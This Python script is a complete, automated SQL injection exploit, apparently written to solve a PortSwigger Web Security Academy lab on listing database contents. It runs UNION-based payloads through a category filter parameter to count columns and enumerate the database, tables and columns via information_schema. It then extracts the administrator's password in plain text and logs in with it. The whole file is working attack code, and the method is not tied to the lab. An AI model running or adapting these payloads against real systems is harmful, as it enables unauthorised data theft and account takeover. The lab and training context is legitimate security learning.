# python sql_injection_solution_5.py -t https://0a3b002404e4ea1c806a26fb000300f7.web-security-academy.net/ --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class SQLInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = requests.Session()
        self.num_column = 0
        self.string_columns = []
        self.database_name = ''
        self.database_tables = []
        self.database_columns = {}

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None

    def find_column(self):
        i = 1
        while True:
            sqli_payload = f"Accessories' ORDER BY {i} --"
            url_encode_sqli_payload = urllib.parse.quote(sqli_payload, safe='')
            url = self.url + f'/filter?category={url_encode_sqli_payload}'
            print(f"[-] DEBUG: {url}")
            res = self.session.get(url)
            if res.status_code == 500:
                self.num_column = i - 1
                return self.num_column
            i += 1

    def find_column_type_string(self):
        num_column = self.find_column()
        print(f"[*] Found {num_column} columns in query")

        for i in range(1, num_column + 1):
            # Tạo list NULL, thay vị trí thứ i bằng 'a'
            columns = ['NULL'] * num_column
            columns[i - 1] = "'a'"  # chú ý: cần quote cho string literal chuỗi
            sqli_payload = f"Accessories' UNION SELECT {', '.join(columns)} --"

            url_encode_sqli_payload = urllib.parse.quote(sqli_payload, safe='')
            url = self.url + f'/filter?category={url_encode_sqli_payload}'
            print(f"[-] DEBUG: {url}")

            res = self.session.get(url)

            # Nếu không có lỗi 500 và response chứa 'a' → cột này là string
            if res.status_code != 500:
                # Kiểm tra thêm: response có chứa 'a' không (tránh false positive)
                # Có thể dùng marker đặc biệt để chắc chắn hơn
                self.string_columns.append(i)
                print(f"[+] Column {i} is string-compatible")

        return self.string_columns

    def extract_database_name(self):
        sqli_payload = f"99' UNION SELECT NULL, 'Results: ' || current_database() --"

        url_encode_sqli_payload = urllib.parse.quote(sqli_payload, safe='')
        url = self.url + f'/filter?category={url_encode_sqli_payload}'
        print(f"[-] DEBUG: {url}")

        res = self.session.get(url)

        match = re.findall(r"(?<=<td>Results:\s).*?(?=</td>)", res.text)
        self.database_name = match[0]
        return match

    def extract_tables_name(self):
        sqli_payload = f"99' UNION SELECT NULL, 'Results: ' || string_agg(table_name, ', ') FROM information_schema.tables WHERE table_catalog='{self.database_name}' AND table_schema='public' --"

        url_encode_sqli_payload = urllib.parse.quote(sqli_payload, safe='')
        url = self.url + f'/filter?category={url_encode_sqli_payload}'
        print(f"[-] DEBUG: {url}")

        res = self.session.get(url)

        match = re.findall(r"(?<=<td>Results:\s).*?(?=</td>)", res.text)
        self.database_tables = [t.strip() for t in match[0].split(',') if t.strip()]
        return self.database_tables

    def extract_columns(self):
        """Lấy toàn bộ column của từng table, lưu vào self.database_columns = {table: [col1, col2, ...]}"""
        if not self.database_tables:
            print("[-] ERROR: No tables found. Run extract_tables_name() first.")
            return {}

        self.database_columns = {}

        for table in self.database_tables:
            sqli_payload = (
                f"99' UNION SELECT NULL, 'Results: ' || string_agg(column_name, ', ') "
                f"FROM information_schema.columns "
                f"WHERE table_catalog='{self.database_name}' "
                f"AND table_schema='public' "
                f"AND table_name='{table}' --"
            )

            url_encode_sqli_payload = urllib.parse.quote(sqli_payload, safe='')
            url = self.url + f'/filter?category={url_encode_sqli_payload}'
            print(f"[-] DEBUG: {url}")

            res = self.session.get(url)

            match = re.findall(r"(?<=<td>Results:\s).*?(?=</td>)", res.text)
            if not match:
                print(f"[-] WARNING: Cannot extract columns for table '{table}'.")
                self.database_columns[table] = []
                continue

            # "id, username, password" -> ['id', 'username', 'password']
            columns = [c.strip() for c in match[0].split(',') if c.strip()]
            self.database_columns[table] = columns
            print(f"[+] Table '{table}' columns: {columns}")

        return self.database_columns

    def extract_users_table_data(self):
        print(f"[-] DEBUG {self.database_tables}")
        user_table = None
        for table in self.database_tables:
            if table.startswith('user'):
                user_table = table
                break

        cols = self.database_columns.get(user_table, [])
        print(f"[*] Columns in {user_table}: {cols}")

        username_column = None
        password_column = None
        for col in cols:
            cl = col.lower()
            # username_lwlxpm → chứa 'user' và 'name'
            if 'user' in cl and 'name' in cl:
                username_column = col
            # password_wcblws → chứa 'pass'
            elif 'pass' in cl:
                password_column = col

        if not username_column or not password_column:
            print(f"[-] ERROR: Cannot detect username/password columns in {cols}")
            return None, None

        print(f"[*] Using columns: {username_column}, {password_column}")


        sqli_payload = f"99' UNION SELECT NULL, 'Username: ' || {username_column} || ' ~ Password: ' || {password_column} FROM {user_table} WHERE {username_column} = 'administrator' --"

        url_encode_sqli_payload = urllib.parse.quote(sqli_payload, safe='')
        url = self.url + f'/filter?category={url_encode_sqli_payload}'
        print(f"[-] DEBUG: {url}")

        res = self.session.get(url)

        match = re.search(r'<td>Username:\s*([^~]+?)\s*~\s*Password:\s*(\S+)(?=</td>)', res.text)

        if match:
            username = match.group(1)
            password = match.group(2)
            print(f"[+] Username: {username}")
            print(f"[+] Password: {password}")
        else:
            print("[-] No match found")

        return username, password

    def login(self, username, password):
        login_url = f"{self.url}/login"
        print(f"\n[*] Step 1: fetch url: {login_url} to get csrf token.")

        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        if not csrf_token:
            print("[-] ERROR: Cannot found CSRF Token in Login page.")
            return False

        print(f"[*] Login with username: {username} and password: {password}")
        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }

        res_post = self.session.post(login_url, data=data)
        if "Log out" in res_post.text or "My account" in res_post.text:
            print("[+] Login successfully!")
            return True

        print("[-] Login failed!")
        return False

def main():
    parser = argparse.ArgumentParser(description="Lab: SQL injection attack, listing the database contents on non-Oracle databases")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = SQLInjectionExploit(args.target, args.proxy)

    print(f"\n[*] Results exploit")

    exploit_bot.find_column()
    exploit_bot.find_column_type_string()
    exploit_bot.extract_database_name()
    exploit_bot.extract_tables_name()
    exploit_bot.extract_columns()
    username, password = exploit_bot.extract_users_table_data()

    print(f"\n[*] Database name: {exploit_bot.database_name}")

    print(f"\n[*] Database tables: {exploit_bot.database_tables}")

    print(f"[*] Database columns:")
    for table, cols in exploit_bot.database_columns.items():
        print(f"    - {table}: {cols}")

    print(f"[*] Credential administrator:")
    print(f"[*] Username: {username}")
    print(f"[*] Password: {password}")
    exploit_bot.login(username=username, password=password)

if __name__ == "__main__":
    main()